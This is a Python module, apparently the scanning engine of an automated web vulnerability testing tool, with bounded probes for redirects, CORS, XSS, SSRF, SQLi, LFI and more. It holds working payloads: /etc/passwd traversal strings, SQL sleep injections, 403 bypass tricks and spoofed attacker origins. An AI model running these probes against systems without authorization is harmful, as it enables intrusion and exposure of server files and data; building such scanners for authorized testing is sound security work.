"""Vuln agent — the scanning engine.

Implemented in pure Python (bounded, read-only probes):
  * open redirect   — parameter replacement + Location/meta/js redirect check
  * CORS            — origin reflection / subdomain-suffix bypass variants
  * 403 bypass      — extension tricks, path normalization, verb tampering
  * cache deception — suffix test-cases on authenticated endpoints
  * XSS reflection  — canary reflection detection (dalfox takes over if
                      installed, with waf-evasion + blind callback flags)
  * SSRF            — OOB-labelled probe injection into URL-like params
  * host header     — reset-password style Host/X-Forwarded-Host variants
                      (observation only: changes are recorded as candidates)
  * SQLi            — error-based markers, then tightly time-bounded probes
  * cookie audit    — session cookies missing HttpOnly/Secure/SameSite
  * email enum      — reset/forgot endpoint response differential
  * rate limit      — own-account lockout probe (policy-gated, default off)

Every finding lands in the state DB with evidence; triage re-verifies.
"""
from __future__ import annotations

import re
import time as _time
from urllib.parse import urlencode, parse_qsl, urlsplit, urlunsplit

from agents.base import Agent
from core.state import Finding
import tools.commands as cmds

# Redirect-style parameter names (methodology + common additions)
REDIRECT_PARAMS = (
    "next", "url", "redirect", "redirect_uri", "redirect_url", "return",
    "returnUrl", "return_to", "goto", "dest", "destination", "continue",
    "callback", "callback_url", "target", "r", "u", "uri", "link",
    "location", "to", "out", "view", "window", "data", "reference",
    "site", "forward", "gohome",
)

# Marker host — RFC 2606 reserved, safe to use as an external destination
MARKER_HOST = "example.org"
MARKER_URL = f"https://{MARKER_HOST}/bh-test"

REDIRECT_PAYLOADS = [
    MARKER_URL,
    "//" + MARKER_HOST,
    "https://google.com@" + MARKER_HOST,
    "https://" + MARKER_HOST + "%2e%2e%2f",
    MARKER_HOST,
]

CORS_ORIGIN_VARIANTS = lambda root: [          # noqa: E731
    "https://evil.com",
    "null",
    f"https://{root}.evil.com",
    f"https://evilevil{root}.com",
    f"https://{root}attacker.com",
]

PATH_403_VARIANTS = [
    "{u}.json", "{u}.txt", "{u}..;/", "{u}/", "{u}%", "{u}#",
    "{u}?", "{u}/..;/", "{u}%2f", "{u}/%2e",
]

VERBS_FOR_TAMPERING = ["POST", "PUT", "PATCH", "HEAD"]

CACHE_SUFFIXES = ["test.css", "test.js", "nonexistent.css",
                  "%2e%2e/test.js", "/t.css"]

XSS_CANARY = 'bh\\"\'<mark>xss</mark>'

# SQL injection: error-based markers first (zero added load), then a
# tightly-bounded time-based stage. All SQLi probes respect the shared
# rate limiter like every other request.
SQLI_ERROR_MARKERS = (
    "sql syntax", "you have an error in your", "mysql_fetch",
    "warning: mysql", "unclosed quotation",
    "quoted string not properly terminated", "postgresql query failed",
    "sqlite3.operationalerror", "microsoft sql server",
    "odbc driver", "syntax error:",
)
SQLI_TIME_PAYLOADS = ("' or sleep(3)#--", "') or sleep(3)#--")
SQLI_TIME_THRESHOLD = 2.5          # seconds beyond baseline

COOKIE_NAME_RE = re.compile(r"sess|sid|token|auth|login|jwt|phpsess", re.I)

EMAIL_ENUM_NONEXISTENT = "definitely-nobody-xyz@example.invalid"

# LFI / directory traversal (methodology: path/file/template params,
# /_nuxt/@fs, double-//, dot-segment sequences)
LFI_PARAM_NAMES = {
    "file", "path", "filepath", "template", "page", "doc", "document",
    "folder", "root", "pg", "style", "view", "content", "lang",
    "module", "cat", "dir", "name", "load", "download",
}
LFI_PAYLOADS = (
    "../../../../../../etc/passwd",
    "....//....//....//etc/passwd",
    "//etc/passwd",
    "/etc/passwd",
    "..%2f..%2f..%2fetc%2fpasswd",
    "/etc/passwd%00.png",
)
LFI_MARKERS = (
    "root:x:0:0", "root:x:", "nobody:x:", "daemon:x:", ":/bin/bash",
    ":/bin/sh", "root:*:0:", "[boot loader]", "operating systems",
)
NUXT_MARKER = "/_nuxt/@fs"      # dev-mode LFI (from the methodology)


class VulnAgent(Agent):
    name = "vuln"
    MAX_REDIRECT_TARGETS = 120
    MAX_CORS_TARGETS = 120
    MAX_403_TARGETS = 80
    MAX_SSRF_TARGETS = 80
    MAX_XSS_TARGETS = 160
    MAX_SQLI_TARGETS = 30
    MAX_COOKIE_ROOTS = 60
    MAX_EMAIL_ENUM_ENDPOINTS = 8
    RATE_LIMIT_PROBE_COUNT = 12

    def run(self, **kwargs) -> dict:
        before = self.ctx.state.finding_count()
        self.test_open_redirect()
        self.test_cors()
        self.test_403_bypass()
        self.test_xss_reflection()
        self.test_ssrf_oob()
        self.test_cache_deception()
        self.test_host_header()
        self.test_sqli()
        self.test_lfi()
        self.test_cookie_flags()
        self.test_email_enumeration()
        self.test_rate_limit_probe()
        new = self.ctx.state.finding_count() - before
        self.log(f"scan complete: {new} new findings "
                 f"(total {self.ctx.state.finding_count()})")
        return self._summary(new_findings=new)

    # ------------------------------------------------------------------
    # helpers
    # ------------------------------------------------------------------

    def _rewrite(self, url, param, value):
        """Replace one query param's value, preserving other params."""
        parts = urlsplit(url)
        pairs = [(k, v) for k, v in parse_qsl(parts.query, keep_blank_values=True)]
        out = []
        replaced = False
        for k, v in pairs:
            if k == param and not replaced:
                out.append((k, value))
                replaced = True
            else:
                out.append((k, v))
        if not replaced:
            out.append((param, value))
        return urlunsplit((parts.scheme, parts.netloc, parts.path,
                           urlencode(out), parts.fragment))

    def _add_finding(self, vuln_type, url, param="", payload="",
                     evidence="", severity="medium", confidence="medium"):
        self.ctx.state.add_finding(Finding(
            vuln_type=vuln_type, url=url, param=param, payload=payload,
            evidence=evidence[:1500], severity=severity,
            confidence=confidence, status="new"))
        self.log(f"  [+] {vuln_type} candidate: {url[:100]} "
                 f"param={param or '-'}")

    def _redirect_param_targets(self):
        targets = []
        for url in self.ctx.state.urls(with_params=True):
            for name, _ in parse_qsl(urlsplit(url).query,
                                     keep_blank_values=True):
                if name.lower() in REDIRECT_PARAMS:
                    targets.append((url, name))
        return targets[:self.MAX_REDIRECT_TARGETS]

    def _urllike_param_targets(self):
        targets = []
        for url in self.ctx.state.urls(with_params=True):
            for name, value in parse_qsl(
                    urlsplit(url).query, keep_blank_values=True):
                if value and value.startswith(("http", "//")):
                    targets.append((url, name))
        return targets[:self.MAX_SSRF_TARGETS]

    def _live_roots(self, limit):
        roots, seen = [], set()
        for url in self.ctx.state.urls():
            parts = urlsplit(url)
            root = f"{parts.scheme}://{parts.netloc}"
            if root not in seen:
                seen.add(root)
                roots.append(root)
        return roots[:limit]

    # ------------------------------------------------------------------
    # 1. open redirect
    # ------------------------------------------------------------------

    def test_open_redirect(self):
        targets = self._redirect_param_targets()
        self.log(f"open redirect: {len(targets)} candidate params")
        for url, param in targets:
            for payload in REDIRECT_PAYLOADS:
                probe = self._rewrite(url, param, payload)
                try:
                    resp = self.ctx.client.get(
                        probe, allow_redirects=False,
                        label=f"redirect:{param}")
                except Exception:  # noqa: BLE001
                    continue
                if resp is None:
                    continue
                loc = resp.headers.get("Location", "") or ""
                if MARKER_HOST in loc and MARKER_HOST not in url:
                    self._add_finding(
                        "open_redirect", probe, param, payload,
                        evidence=f"Location: {loc}",
                        severity="low", confidence="high")
                    break   # confirmed on this param; stop variants
                body = self.ctx.client.body_of(resp, 4000).lower()
                if f"//{MARKER_HOST}" in body or \
                        f"https://{MARKER_HOST}" in body:
                    # possible client-side (JS/meta) redirect
                    self._add_finding(
                        "open_redirect", probe, param, payload,
                        evidence=f"client-side redirect body mention of "
                                 f"{MARKER_HOST}",
                        severity="low", confidence="medium")
                    break

    # ------------------------------------------------------------------
    # 2. CORS misconfiguration
    # ------------------------------------------------------------------

    def test_cors(self):
        roots = self._live_roots(self.MAX_CORS_TARGETS)
        root_domain = self.ctx.config.root_domain
        self.log(f"CORS: {len(roots)} hosts to test")
        from urllib.parse import urlsplit as _us
        for root in roots:
            host = _us(root).hostname or ""
            blocked_before = (self.ctx.client.host_state.get(host)
                              or {}).get("blocked", 0)
            # probe the root AND up to 4 DISTINCT discovered paths on this
            # host — CORS policy often differs per endpoint (e.g. /api/*).
            from urllib.parse import urlsplit
            probe_urls = [root + "/"]
            seen = {root + "/"}
            for url in self.ctx.state.urls():
                if urlsplit(url).netloc != urlsplit(root).netloc:
                    continue
                # a bare-root duplicate (connect/crawl) consumes a slot
                # without adding information — skip it
                if url.rstrip("/") == root.rstrip("/"):
                    continue
                # skip known-blocked URLs: they just re-trigger the WAF
                # cooldown without teaching us anything about CORS
                if self.ctx.state.url_status(url) in (401, 403):
                    continue
                if url not in seen:
                    seen.add(url)
                    probe_urls.append(url)
                    if len(probe_urls) >= 5:
                        break
            for probe_url in probe_urls:
                hit = False
                for origin in CORS_ORIGIN_VARIANTS(root_domain):
                    headers = {"Origin": origin}
                    try:
                        resp = self.ctx.client.get(
                            probe_url, headers=headers,
                            label=f"cors:{origin}")
                    except Exception:  # noqa: BLE001
                        continue
                    if resp is None:
                        continue
                    acao = resp.headers.get("Access-Control-Allow-Origin",
                                            "")
                    acac = resp.headers.get(
                        "Access-Control-Allow-Credentials", "")
                    reflected = acao == origin and origin != "null"
                    st = self.ctx.client.host_state.get(host) or {}
                    if st.get("blocked", 0) > blocked_before:
                        self.log(f"  [waf] {host} engaged during CORS "
                                 "probing — moving on")
                        hit = True      # treat as done for this host
                        break
                    if reflected or (acao == "null" and origin == "null"):
                        creds = acac.lower() == "true"
                        severity = "high" if creds else "medium"
                        self._add_finding(
                            "cors_misconfiguration", probe_url, "Origin",
                            origin,
                            evidence=f"ACAO={acao} ACAC={acac}",
                            severity=severity,
                            confidence="high" if creds else "medium")
                        hit = True
                        break        # enough for this endpoint
                if hit:
                    break            # one endpoint per host is enough

    # ------------------------------------------------------------------
    # 3. 403 bypass
    # ------------------------------------------------------------------

    def test_403_bypass(self):
        blocked = [u for u in self.ctx.state.urls()
                   if self.ctx.state.url_status(u) in (401, 403)]
        blocked = blocked[:self.MAX_403_TARGETS]
        self.log(f"403 bypass: {len(blocked)} blocked URLs")
        for url in blocked:
            confirmed = False
            for template in PATH_403_VARIANTS:
                probe = template.format(u=url)
                try:
                    resp = self.ctx.client.get(probe,
                                              label="403:path-variant")
                except Exception:  # noqa: BLE001
                    continue
                if resp is None:
                    continue
                if 200 <= resp.status_code < 300:
                    self._add_finding(
                        "403_bypass", probe, "path-variant", template,
                        evidence=f"status {resp.status_code} (was 403)",
                        severity="medium", confidence="medium")
                    confirmed = True
                    break
            if confirmed:
                continue
            # verb tampering
            for verb in VERBS_FOR_TAMPERING:
                try:
                    resp = self.ctx.client.request(
                        verb, url, label=f"403:verb-{verb}")
                except Exception:  # noqa: BLE001
                    continue
                if resp is None:
                    continue
                if 200 <= resp.status_code < 300:
                    self._add_finding(
                        "403_bypass", url, "verb-tampering", verb,
                        evidence=f"{verb} -> {resp.status_code} (GET was 403)",
                        severity="medium", confidence="medium")
                    break

    # ------------------------------------------------------------------
    # 4. XSS reflection (canary + dalfox hand-off)
    # ------------------------------------------------------------------

    def test_xss_reflection(self):
        urls = self.ctx.state.urls(with_params=True)[:self.MAX_XSS_TARGETS]
        self.log(f"XSS reflection: {len(urls)} parameterized URLs")
        candidates = 0
        for url in urls:
            probe = self._canary_inject(url)
            if probe == url:
                continue
            try:
                resp = self.ctx.client.get(probe, label="xss-canary")
            except Exception:  # noqa: BLE001
                continue
            if resp is None:
                continue
            body = resp.text or ""
            if XSS_CANARY in body or "<mark>xss</mark>" in body:
                self._add_finding(
                    "reflected_xss", probe, self._first_param_name(url),
                    XSS_CANARY,
                    evidence="canary reflected unescaped in response body",
                    severity="medium", confidence="medium")
                candidates += 1
        if self.ctx.runner.has("dalfox"):
            self._dalfox_scan(urls)

    def _canary_inject(self, url):
        pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True)
        if not pairs:
            return url
        first = pairs[0][0]
        return self._rewrite(url, first, XSS_CANARY)

    def _first_param_name(self, url):
        pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True)
        return pairs[0][0] if pairs else ""

    def _dalfox_scan(self, urls):
        """Hand the full URL list to dalfox (waf-evasion + deep domxss)."""
        blind_host = ""
        if getattr(self.ctx.oob, "host", ""):
            blind_host = self.ctx.oob.host
        urls_file = "dalfox-input.txt"
        path = f"{self.ctx.loot_dir}/{urls_file}"
        with open(path, "w", encoding="utf-8") as fh:
            fh.write("\n".join(urls))
        out = "dalfox-results.txt"
        self.ctx.runner.run(
            cmds.cmd_dalfox_file(urls_file, out,
                                 proxy=None, blind_host=blind_host),
            timeout=3600, out_file=out)
        try:
            with open(f"{self.ctx.loot_dir}/{out}", encoding="utf-8",
                      errors="replace") as fh:
                for line in fh:
                    if "VULN" in line or "identified" in line.lower():
                        self._add_finding(
                            "reflected_xss", line.strip()[:200],
                            evidence=f"dalfox: {line.strip()[:300]}",
                            severity="high", confidence="high")
        except FileNotFoundError:
            pass

    # ------------------------------------------------------------------
    # 5. SSRF via OOB probes
    # ------------------------------------------------------------------

    def test_ssrf_oob(self):
        oob = self.ctx.oob
        if not getattr(oob, "host", ""):
            self.log("SSRF OOB: no OOB host configured — "
                     "URL-like params recorded as candidates only")
            for url, name in self._urllike_param_targets():
                self.ctx.state.add_param(name, url, "GET", "url-like")
            return
        targets = self._urllike_param_targets()
        self.log(f"SSRF OOB: {len(targets)} URL-like params")
        for url, name in targets:
            probe_url = oob.new_probe(note=url)
            probe = self._rewrite(url, name, probe_url)
            try:
                self.ctx.client.get(probe, label=f"ssrf:{name}")
            except Exception:  # noqa: BLE001
                continue
        fired = oob.poll_all()
        for label, record in fired.items():
            note = oob.probes.get(label, ("", ""))[1]
            self._add_finding(
                "ssrf", note, "url-like param", label,
                evidence=f"OOB callback: {record}",
                severity="high", confidence="high")

    # ------------------------------------------------------------------
    # 6. cache deception (needs an authenticated session)
    # ------------------------------------------------------------------

    def test_cache_deception(self):
        sessions = self.ctx.state.sessions()
        if not sessions:
            self.log("cache deception: no sessions — skipped "
                     "(run the auth phase first)")
            return
        self.log(f"cache deception: {len(sessions)} session(s)")
        for sess in sessions[:2]:
            cookies = self._session_cookies(sess)
            if not cookies:
                continue
            # probe a known profile-ish endpoint with each suffix
            for url in self._profile_urls(sess["host"]):
                for suffix in CACHE_SUFFIXES:
                    probe = f"{url.rstrip('/')}/{suffix}"
                    try:
                        with self.ctx.client.cookie_scope(cookies):
                            r1 = self.ctx.client.get(probe,
                                                     label="cache-deco")
                    except Exception:  # noqa: BLE001
                        continue
                    if r1 is None:
                        continue
                    markers = self._cache_markers(r1)
                    if not markers:
                        continue
                    try:
                        with self.ctx.client.cookie_scope(cookies):
                            r2 = self.ctx.client.get(probe,
                                                     label="cache-deco-2")
                    except Exception:  # noqa: BLE001
                        continue
                    if r2 is not None and self._cache_markers(r2):
                        self._add_finding(
                            "cache_deception", probe, "url-suffix", suffix,
                            evidence=f"cache markers: {markers}",
                            severity="medium", confidence="medium")

    def _profile_urls(self, host):
        guesses = [f"https://{host}/profile", f"https://{host}/account",
                   f"https://{host}/settings", f"https://{host}/api/me",
                   f"https://{host}/user"]
        return self.ctx.scope.filter_urls(guesses)

    def _cache_markers(self, resp):
        h = resp.headers
        markers = []
        if (h.get("X-Cache", "").lower() == "hit"
                or h.get("cf-cache-status", "").lower() == "hit"
                or h.get("X-Cache-Lookup", "").lower() == "hit"):
            markers.append("cache-HIT")
        age = h.get("Age")
        if age and age.isdigit() and int(age) > 0:
            markers.append(f"age={age}")
        if not h.get("Cache-Control", "").lower().startswith("no-store"):
            markers.append("missing-no-store")
        return markers

    def _session_cookies(self, session):
        data = session.get("data") or {}
        cookies = data.get("cookies") or {}
        return cookies if isinstance(cookies, dict) else {}

    # ------------------------------------------------------------------
    # 7. host header manipulation (observation only)
    # ------------------------------------------------------------------

    def test_host_header(self):
        reset_urls = [u for u in self.ctx.state.urls()
                      if any(w in u.lower() for w in
                             ("reset", "forgot", "recover", "verify"))]
        reset_urls = reset_urls[:10]
        if not reset_urls:
            self.log("host header: no reset/verify endpoints found")
            return
        attacker_host = "attacker.invalid"
        variants = [
            {"Host": attacker_host},
            {"X-Forwarded-Host": attacker_host},
            {"X-Host": attacker_host},
            {"X-Forwarded-Server": attacker_host},
        ]
        for url in reset_urls:
            for headers in variants:
                try:
                    resp = self.ctx.client.get(url, headers=headers,
                                               label="host-header")
                except Exception:  # noqa: BLE001
                    continue
                if resp is None:
                    continue
                body = resp.text or ""
                if attacker_host in body:
                    self._add_finding(
                        "host_header_injection", url,
                        list(headers.keys())[0], attacker_host,
                        evidence="attacker host reflected in response body "
                                 "(possible poisoned links)",
                        severity="medium", confidence="medium")

    # ------------------------------------------------------------------
    # 8. SQL injection (error-based, then tightly-bounded time-based)
    # ------------------------------------------------------------------

    def test_sqli(self):
        urls = self.ctx.state.urls(with_params=True)[:self.MAX_SQLI_TARGETS]
        self.log(f"SQLi: {len(urls)} parameterized URLs")
        for url in urls:
            pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True)
            for name, _ in pairs:
                if self._sqli_error_based(url, name):
                    continue           # error confirmed; no need for timing
                self._sqli_time_based(url, name)

    def _sqli_error_based(self, url, name) -> bool:
        probe = self._rewrite(url, name, "'\"")
        try:
            resp = self.ctx.client.get(probe, label=f"sqli-error:{name}")
        except Exception:  # noqa: BLE001
            return False
        if resp is None:
            return False
        body = (resp.text or "")[:20000].lower()
        for marker in SQLI_ERROR_MARKERS:
            if marker in body:
                self._add_finding(
                    "sql_injection", probe, name, "'\"",
                    evidence=f"SQL error marker in response: {marker!r}",
                    severity="high", confidence="high")
                return True
        return False

    def _sqli_time_based(self, url, name):
        """Bounded: baseline timing, then each time payload once. Uses
        requests' per-request elapsed (excludes limiter sleeps)."""
        try:
            baseline = self.ctx.client.get(url, label="sqli-baseline")
        except Exception:  # noqa: BLE001
            return
        if baseline is None:
            return
        base_ms = baseline.elapsed.total_seconds()
        for payload in SQLI_TIME_PAYLOADS:
            probe = self._rewrite(url, name, payload)
            try:
                resp = self.ctx.client.get(probe, label=f"sqli-time:{name}")
            except Exception:  # noqa: BLE001
                continue
            if resp is None:
                continue
            took = resp.elapsed.total_seconds()
            if took - base_ms >= SQLI_TIME_THRESHOLD:
                self._add_finding(
                    "sql_injection", probe, name, payload,
                    evidence=f"time-based: baseline {base_ms:.2f}s, "
                             f"payload {took:.2f}s",
                    severity="high", confidence="high")
                return          # confirmed; stop further payloads

    # ------------------------------------------------------------------
    # 9a. LFI / directory traversal
    # ------------------------------------------------------------------

    def test_lfi(self):
        targets = []
        for url in self.ctx.state.urls(with_params=True)[:80]:
            for name, _ in parse_qsl(urlsplit(url).query,
                                     keep_blank_values=True):
                if name.lower() in LFI_PARAM_NAMES:
                    targets.append((url, name))
        # _nuxt dev-mode check on any collected JS/HTML reference
        nuxt_hits = [u for u in self.ctx.state.urls()
                     if NUXT_MARKER in u]
        self.log(f"LFI: {len(targets)} file/path params, "
                 f"{len(nuxt_hits)} nuxt-dev references")
        for url, name in targets[:25]:
            for payload in LFI_PAYLOADS:
                probe = self._rewrite(url, name, payload)
                try:
                    resp = self.ctx.client.get(probe, label=f"lfi:{name}")
                except Exception:  # noqa: BLE001
                    continue
                if resp is None:
                    continue
                body = (resp.text or "")[:20000]
                for marker in LFI_MARKERS:
                    if marker in body:
                        self._add_finding(
                            "lfi", probe, name, payload,
                            evidence=f"file content marker {marker!r} "
                                     f"in response: {body[:300]}",
                            severity="high", confidence="high")
                        break           # confirmed; stop payloads

    # ------------------------------------------------------------------
    # 9b. cookie security audit
    # ------------------------------------------------------------------

    def test_cookie_flags(self):
        roots = self._live_roots(self.MAX_COOKIE_ROOTS)
        self.log(f"cookie audit: {len(roots)} hosts")
        for root in roots:
            try:
                resp = self.ctx.client.get(root + "/", label="cookie-audit")
            except Exception:  # noqa: BLE001
                continue
            if resp is None:
                continue
            for raw in self._set_cookie_headers(resp):
                parts = raw.split(";", 1)
                name = parts[0].split("=", 1)[0].strip()
                attrs = parts[1].lower() if len(parts) > 1 else ""
                if not COOKIE_NAME_RE.search(name):
                    continue
                missing = [flag for flag in ("httponly", "secure",
                                             "samesite")
                           if flag not in attrs]
                if missing:      # session cookie with any missing flag
                    self._add_finding(
                        "insecure_cookie_flags", root + "/",
                        "Set-Cookie", name,
                        evidence=f"cookie {name!r} missing: {missing}",
                        severity="low", confidence="high")

    def _set_cookie_headers(self, resp):
        try:
            return resp.raw.headers.getlist("Set-Cookie")
        except AttributeError:
            value = resp.headers.get("Set-Cookie")
            return [value] if value else []

    # ------------------------------------------------------------------
    # 10. email enumeration on reset/forgot endpoints
    # ------------------------------------------------------------------

    def test_email_enumeration(self):
        own_email = (self.ctx.config.auth or {}).get("test_email", "")
        if not own_email:
            self.log("email enumeration: no auth.test_email configured "
                     "— skipped")
            return
        reset_urls = [u for u in self.ctx.state.urls()
                      if any(w in u.lower() for w in
                             ("reset", "forgot", "recover", "password"))
                      ][:self.MAX_EMAIL_ENUM_ENDPOINTS]
        if not reset_urls:
            self.log("email enumeration: no reset/forgot endpoints found")
            return
        self.log(f"email enumeration: {len(reset_urls)} endpoints")
        for url in reset_urls:
            try:
                r_ghost = self.ctx.client.post(
                    url, json={"email": EMAIL_ENUM_NONEXISTENT},
                    label="email-enum:ghost")
                r_own = self.ctx.client.post(
                    url, json={"email": own_email}, label="email-enum:own")
            except Exception:  # noqa: BLE001
                continue
            if r_ghost is None or r_own is None:
                continue
            ghost_body = (r_ghost.text or "").lower()[:2000]
            own_body = (r_own.text or "").lower()[:2000]
            different = (r_ghost.status_code != r_own.status_code or
                        ghost_body != own_body and
                        any(w in ghost_body for w in
                            ("not found", "doesn't exist", "does not exist",
                             "no user", "unregistered")))
            if different:
                self._add_finding(
                    "email_enumeration", url, "email",
                    EMAIL_ENUM_NONEXISTENT,
                    evidence=f"ghost: {r_ghost.status_code} "
                             f"{ghost_body[:120]!r} / own: "
                             f"{r_own.status_code} {own_body[:120]!r}",
                    severity="low", confidence="medium")

    # ------------------------------------------------------------------
    # 11. rate-limit probe on YOUR OWN account (policy-gated)
    # ------------------------------------------------------------------

    def test_rate_limit_probe(self):
        if not self.ctx.guard.action_allowed("ratelimit_probe"):
            self.log("rate-limit probe: gated off by policy "
                     "(allow_ratelimit_probe=false) — skipped")
            return
        auth = self.ctx.config.auth or {}
        login_url = auth.get("login_url", "")
        email = auth.get("test_email", "")
        if not (login_url and email):
            self.log("rate-limit probe: auth.login_url/test_email missing "
                     "— skipped")
            return
        self.log(f"rate-limit probe: {self.RATE_LIMIT_PROBE_COUNT} wrong-"
                 f"password attempts on OWN account ({email})")
        blocked_after = None
        for i in range(self.RATE_LIMIT_PROBE_COUNT):
            try:
                resp = self.ctx.client.post(
                    login_url,
                    json={"email": email,
                          "password": f"wrong-{_time.time()}-{i}"},
                    label=f"ratelimit:{i}")
            except Exception:  # noqa: BLE001
                continue
            if resp is None:
                continue
            code = resp.status_code
            body = (resp.text or "")[:500].lower()
            if code in (429, 403, 418) or \
                    any(w in body for w in ("too many", "rate limit",
                                            "locked", "captcha",
                                            "try again later")):
                blocked_after = i + 1
                break
        if blocked_after is None:
            self._add_finding(
                "rate_limit", login_url, "password", "",
                evidence=f"{self.RATE_LIMIT_PROBE_COUNT} sequential wrong-"
                         "password attempts without lockout/captcha "
                         "(own account)",
                severity="low", confidence="medium")
        else:
            self.log(f"rate limiting engaged after {blocked_after} "
                     "attempts — no finding")
